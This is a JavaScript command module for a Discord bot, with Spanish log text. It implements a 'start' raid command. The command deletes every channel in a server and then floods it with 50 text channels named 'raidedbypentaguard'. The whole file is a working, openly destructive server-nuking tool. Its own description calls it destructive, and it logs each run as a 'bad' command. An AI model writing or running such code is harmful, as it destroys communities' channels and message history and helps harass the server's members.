const { ChannelType } = require("discord.js");
const { safeSend } = require("./_shared");

module.exports = {
  name: "start",
  description: "Borra canales y crea nuevos (destructivo).",
  guildOnly: true,
  userPerms: ["MANAGE_CHANNELS"],
  botPerms: ["MANAGE_CHANNELS"],
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:start ejecutado", { guild: ctx.guild.id, by: ctx.user.id });
    const channels = Array.from(ctx.guild.channels.cache.values());
    await Promise.all(
      channels.map((channel) =>
        ctx.queue.push(
          () =>
            channel.delete().catch((e) => {
              ctx.logger.warn("start delete fallo", { channel: channel.id, error: e.message });
              return null;
            }),
          { label: `start:delete:${channel.id}` }
        )
      )
    );

    const creates = [];
    for (let i = 0; i < 50; i += 1) {
      creates.push(
        ctx.queue.push(
          () =>
            ctx.guild.channels
              .create({ name: "raidedbypentaguard", type: ChannelType.GuildText })
              .catch((e) => {
                ctx.logger.warn("start create fallo", { error: e.message });
                return null;
              }),
          { label: `start:create:${i}` }
        )
      );
    }
    await Promise.all(creates);
  },
};
